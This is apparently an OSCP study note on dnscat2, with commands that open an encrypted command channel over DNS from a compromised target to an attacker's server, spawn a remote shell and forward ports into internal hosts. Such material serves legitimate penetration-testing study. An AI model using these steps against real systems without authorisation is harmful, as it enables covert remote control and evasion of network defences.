# dnscat2

## When

The pivot can only send DNS out, and you need a shell or a port forward through port 53.

## Goal

Open an encrypted command channel over DNS, then use it for a shell or a TCP tunnel.

## How it works

The client encodes data in the **subdomain** of a DNS query; the server answers in the record. Traffic looks like ordinary DNS.

```text
client  →  <data>.yourdomain.com  →  your authoritative DNS server
        ←  TXT / CNAME / MX answer
```

> Two ways to connect, and one of them must be available:
> 1. **Authoritative DNS** for a domain you control — the client resolves the domain, the query reaches you.
> 2. **Direct mode** — the client sends straight to your IP on UDP/53 (`--dns server=`).

> Without either, dnscat2 cannot connect. Check this before planning around DNS.

## Install

```shell
sudo apt install dnscat2
```

> The metapackage installs `dnscat2-server` (Ruby, on Kali) and `dnscat2-client` (C, on the target). The client binary is `dnscat`.

## Server — on Kali

```shell
sudo dnscat2-server <domain>
```

> Listens on UDP/53. Needs root for port 53.

```shell
sudo dnscat2-server --dns 'host=0.0.0.0,port=53531,domain=<domain>'
```

> Non-standard port, for when 53 is taken or you tunnel through another host.

```shell
sudo dnscat2-server --dns 'host=0.0.0.0,port=53' --security=open
```

> `--security=open` accepts unencrypted clients. Needed only if the client runs `--no-encryption`.

## Client — on the target

```shell
./dnscat <domain>
```

> Resolves the domain through the target's DNS server, which forwards to your authoritative server.

```shell
./dnscat --dns server=<kali-ip>,port=53
```

> Direct mode: no authoritative domain needed. The practical path on a lab network, and the one firewalls block most often.

```shell
./dnscat --ping <domain>
```

> Confirms the server answers, without opening a session. Do this first.

## Console

```shell
dnscat2> windows
```

```text
0 :: main [active]
  dns1 :: DNS Driver running on 0.0.0.0:53 domains = <domain> [*]
  1 :: command session (ubuntu-64)
  2 :: sh (ubuntu-64) [*]
```

> `sessions` is an alias. `[*]` marks a window with activity since you last looked.

```shell
dnscat2> window -i 1
```

> Interact with a window by number. `session -i 1` is the same command.

```shell
dnscat2> help
```

> Lists the commands. `?` is **not** a documented alias — use `help`.

```shell
dnscat2> window --help
```

> Every command accepts `--help` for its own syntax.

```shell
dnscat2> kill 2
```

> Ends a session. `ctrl-z` returns to the parent window without killing it.

## Shell

```shell
dnscat2> window -i 1
```

```text
command session (ubuntu-64) 1> shell
```

> `shell` runs **inside a command session**, not from `main`. It spawns a new window with an interactive shell.

```shell
dnscat2> window -i 2
```

> Slow — every keystroke is a DNS query — but it works when nothing else does.

## Port forwarding

```shell
dnscat2> window -i 1
```

```text
command session (ubuntu-64) 1> listen 127.0.0.1:4455 10.10.10.20:445
```

> `listen` runs **inside a command session**. Syntax is the same as `ssh -L`:

```text
listen [lhost:]lport rhost:rport
```

> `lhost` defaults to `0.0.0.0`. The server listens on `lport` **on Kali**; connections are forwarded through the client to `rhost:rport`, resolved **from the target**.

```shell
dnscat2> tunnels
```

> Lists the active tunnels.

```shell
smbclient -p 4455 -L //127.0.0.1/ -U <user> --password='<pass>'
```

> Connect to `127.0.0.1:<lport>` on Kali. `smbclient` uses `-p` for the port.

## Common mistakes

```text
No authoritative DNS, no --dns server  → nowhere to connect
listen from the main window            → must run inside a command session
shell from the main window             → same
? for help                             → use help
Port 53 without root                   → use --dns port=53531
Client --no-encryption, server default → rejected, add --security=open
Expecting speed                        → every packet is a DNS query
Firewall blocks direct UDP/53          → direct mode fails, need the authoritative path
```

## Next

| Finding | Go to |
| --- | --- |
| Shell over DNS | enumerate the internal host |
| Port forwarded to Kali | connect to `127.0.0.1:<lport>` |
| DNS blocked | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/HTTP Tunneling/HTTP Tunneling\|HTTP Tunneling]] |
| Need a full subnet | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng\|Ligolo-ng]] |

## Related

- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/HTTP Tunneling/DNS Tunneling|DNS Tunneling]] — the full note
- [[OSCP/TTP/🔀 Lateral Movement/Playbook|Playbook]]
- [[OSCP/TTP/🔀 Lateral Movement/Checklist|Checklist]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/HTTP Tunneling/HTTP Tunneling|HTTP Tunneling]]

## References

- https://github.com/iagox86/dnscat2
- https://www.kali.org/tools/dnscat2/
